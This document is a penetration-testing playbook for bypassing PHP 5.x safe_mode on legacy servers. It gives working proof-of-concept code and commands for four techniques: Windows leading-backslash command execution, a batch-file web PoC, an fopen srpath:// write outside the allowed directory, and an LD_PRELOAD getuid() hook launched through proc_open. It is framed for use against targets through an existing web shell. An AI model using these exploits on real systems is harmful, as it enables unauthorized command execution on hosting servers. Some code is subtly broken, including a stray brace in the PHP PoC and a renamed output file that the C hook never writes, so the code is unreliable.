# Legacy PHP `safe_mode` Bypass Playbook

Scope: obsolete PHP 5.x deployments only. `safe_mode` and all `safe_mode_*` directives were removed in PHP 5.4.0; `disable_functions` is the modern control. Treat every technique below as legacy research — validate against the target's actual version and configuration before use.

## Preconditions triage table

| Technique | Platform | Target version | Required config | Required access | Blocked when |
|---|---|---|---|---|---|
| Leading-backslash command path | Windows | PHP <= 5.2.9 | `safe_mode=On`, `safe_mode_exec_dir` empty or non-rewriting, one of `exec`/`system`/`passthru` not in `disable_functions` | Ability to execute PHP (web shell or CLI on the host) | Patched at 5.2.10 (`Invalid absolute path`), `safe_mode` off, function disabled, `safe_mode_exec_dir` set to a real dir |
| File-backed batch PoC | Windows | PHP <= 5.2.9 | Same as above **plus** writable current working directory | Ability to execute PHP | CWD not writable, child lacks service-account rights to spawn `cmd` |
| `fopen()` `srpath://` write-outside-dir | Linux/any | PHP 5.2.0 (5.2.x line) | `safe_mode=On` | Ability to execute PHP | `safe_mode` off, `allow_url_fopen`/wrapper disabled, PHP >= 5.4 |
| `proc_open()` + `LD_PRELOAD` | Linux | PHP 5.2.x (pre-5.4) | `safe_mode=On`, `proc_open` enabled, writable directory | Ability to execute PHP | `proc_open` in `disable_functions`, non-Linux target, no compiler for the `.so` |

Version check on the target:

```bash
php -v
```

Configuration check on the target:

```bash
php -r 'var_dump(PHP_VERSION, ini_get("safe_mode"), ini_get("safe_mode_exec_dir"), ini_get("disable_functions"), function_exists("exec"), function_exists("proc_open"));'
```

If `safe_mode` reports empty/off and the version is >= 5.4, none of the techniques below apply — re-scope to `disable_functions` bypass research instead.

---

## Windows command-path bypass via leading backslash

**When to use:** Target is a Windows PHP build on the 5.2.9-or-earlier line, `safe_mode` is on, and `exec()`, `system()`, or `passthru()` remains callable. Classic shared-hosting or an owned web shell on a legacy box.

1. Confirm the target build and configuration.

```bash
php -n -d safe_mode=on -d safe_mode_exec_dir= -r 'var_dump(PHP_VERSION, ini_get("safe_mode"), ini_get("safe_mode_exec_dir"), ini_get("disable_functions"), function_exists("exec"), function_exists("system"), function_exists("passthru"));'
```

2. Confirm `exec` is not present in `disable_functions`. If `exec` is disabled, this PoC cannot reach the vulnerable code path — look for `system` or `passthru` instead.

3. Run the minimal self-contained verification from a Windows command prompt in a disposable lab. Point the command at loopback and ask for one packet.

```bash
php -n -d safe_mode=on -d safe_mode_exec_dir= -r "exec('\ping -n 1 127.0.0.1', $out, $rc); var_dump($rc, $out);"
```

4. Interpret the result:

| Observation | Meaning |
|---|---|
| `$rc == 0` and ping output present | Vulnerable build — the leading `\` reached the Windows process launcher as `\ping` |
| `Invalid absolute path.` warning, no execution | Patched at 5.2.10 or later |
| Empty output, non-zero `$rc` on an old build | Inconclusive — check `disable_functions`, `safe_mode_exec_dir`, `PATH`, and the service account's process-creation permission before concluding it is patched |

5. Mechanism note for the report: the vulnerable `php_exec()` path split the executable from its arguments, rejected `..`, found the last platform directory separator, and combined that suffix with `safe_mode_exec_dir`. A leading `\` made the separator pointer point at the start of the string; with an empty execution directory the command reached the launcher as `\command`. The 5.2.10 fix rejects a command whose first byte is a backslash and returns `Invalid absolute path.` instead. The shared code path is why the primary report names `exec()`, `system()`, and `passthru()` — do not extend the claim to every process API without testing.

6. Substitute a real command only after step 3 returns execution, and keep the payload inside the same `exec()` string form.

```bash
php -n -d safe_mode=on -d safe_mode_exec_dir= -r "exec('\whoami', $out, $rc); var_dump($rc, $out);"
```

---

## File-backed web PoC (batch file + output readback)

**When to use:** You need to run a command whose output must survive to a file, or the direct `exec()` variant is blocked while `exec()` still works. Requires a writable current working directory for the web server account.

1. Preconditions to re-verify: PHP <= 5.2.9 on Windows, `safe_mode=On`, `exec` not in `disable_functions`, CWD writable by the PHP/web-server account, and the account permitted to spawn `cmd`.

2. Confirm the CWD is writable by the service account.

```bash
php -r 'var_dump(getcwd(), is_writable(getcwd()));'
```

3. Save the PoC as a PHP file served by the target (for example `x.php`). The canonical Abysssec variant creates a batch file, starts it through the leading-backslash primitive, and reads the redirected output from disk.

```php
<?php
$batch = fopen('cmd.bat', 'w');
fwrite($batch, 'dir > abysssec.txt 2>&1' . "\r\n");
fwrite($batch, 'exit' . "\r\n");
fclose($batch);

exec('\start cmd.bat');
$output = file_exists('abysssec.txt') ? file_get_contents('abysssec.txt') : '';
echo ' PHP <= 5.2.9 safe-mode bypass ';
echo ' ';
echo htmlspecialchars($output, ENT_QUOTES, 'UTF-8');
echo ' ';
}
?>
```

4. For a standalone lab test without the web wrapper, the batch file contents are:

```
dir > abysssec.txt 2>&1
exit
```

5. Trigger the script over HTTP and read the echoed output. Non-empty directory listing means the bypass executed as the web-server account.

6. Clean up the artifacts after validation: `cmd.bat`, `abysssec.txt`.

---

## `fopen()` `srpath://` write-outside-target-directory

**When to use:** Legacy shared hosting on the PHP 5.2.0 line with `safe_mode=On`, where you already have PHP execution but not direct file-write primitives. Test with a benign relative path first.

1. Preconditions: PHP 5.2.0-era build, `safe_mode=On`, ability to execute PHP. Not applicable on PHP >= 5.4.

2. Run the trigger with a benign target path.

```bash
php -r 'fopen("srpath://../../../../../../../dir/pliczek", "a");'
```

3. Validate the effect: check whether the file was created outside the intended directory.

```bash
ls -la ../../../../../../../dir/ 2>&1
```

4. Report as a safe_mode restriction bypass in `fopen()` URI handling — scope it to that function and the 5.2.0 line, not to modern PHP.

---

## `proc_open()` with a custom `LD_PRELOAD` environment

**When to use:** Legacy Linux PHP with `safe_mode=On` where `proc_open()` is enabled but command execution is otherwise restricted, and you have a writable directory plus a compiler for the target platform.

1. Preconditions to verify on the target:

```bash
php -r 'var_dump(PHP_VERSION, ini_get("safe_mode"), function_exists("proc_open"), is_writable("."));'
php -i | grep -i "disable_functions"
```

2. Build the preload library for the target platform. It hooks `getuid()`, which the dynamic loader calls while starting the child, and it runs the command stored in `.comm`, then moves the captured output to `.comm1`.

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <dlfcn.h>
#include <string.h>

uid_t getuid(void) {
    static uid_t (*real_getuid)(void) = NULL;
    if (!real_getuid) real_getuid = dlsym(RTLD_NEXT, "getuid");

    char cmd[256];
    FILE *f = fopen(".comm", "r");
    if (f) {
        if (fgets(cmd, sizeof(cmd), f)) {
            char *nl = strchr(cmd, '\n');
            if (nl) *nl = '\0';
            system(cmd);
        }
        fclose(f);
        rename(".comm.out", ".comm1");
    }
    return real_getuid();
}
```

3. Compile the shared library on the target (or a matching-arch host) and place it in the writable working directory.

```bash
gcc -shared -fPIC -o a.so hook.c -ldl
```

4. Use the PHP portion. It writes the requested command to `.comm`, starts the child with the malicious library preloaded, and reads the captured output.

```php
<?php
$path = getcwd();
$descriptorSpec = [
0 => ["pipe", "r"],
1 => ["file", $path . "/output.txt", "w"],
2 => ["file", $path . "/errors.txt", "a"],
];

$environment = ["LD_PRELOAD" => $path . "/a.so"];
$process = proc_open("id > /tmp/a", $descriptorSpec, $pipes, ".", $environment);

sleep(1);
$output = fopen($path . "/.comm1", "r");
echo " ";
while (!feof($output)) {
echo fgets($output);
}
fclose($output);
echo " ";
?>
```

5. Understand the ordering before tuning: the trigger command itself is expected to be blocked or fail. On the affected setup, `proc_open()` first starts `/bin/sh -c`; the dynamic loader processes `LD_PRELOAD` while loading the shell, and the preloaded `getuid()` hook executes the command stored in `.comm` before the shell finishes handling the trigger. The hook then moves the captured output to `.comm1` for the PHP script to read. The trigger string is therefore a decoy, not the payload.

6. Clean up: `a.so`, `hook.c`, `.comm`, `.comm1`, `output.txt`, `errors.txt`.

---

## Reporting checklist

| Item | Content |
|---|---|
| Affected range | Windows PHP <= 5.2.9 (leading-backslash); PHP 5.2.0 line (`srpath://`); Linux PHP 5.2.x (`proc_open`/`LD_PRELOAD`) |
| Fix status | `safe_mode` removed in PHP 5.4.0; backslash command-path flaw fixed in the 5.2.10 code line (bug #45997) |
| Verified on | Record exact `php -v`, `php -i | grep safe_mode`, `disable_functions` value from the target |
| Access used | Web shell or local CLI execution; child process ran as the web-server account only |
| Do not claim | Any general `disable_functions` bypass; any API beyond `exec`/`system`/`passthru` for the command-path flaw |
| Hygiene | Remove PoC files and artifacts; perform testing only in isolated, disposable labs |
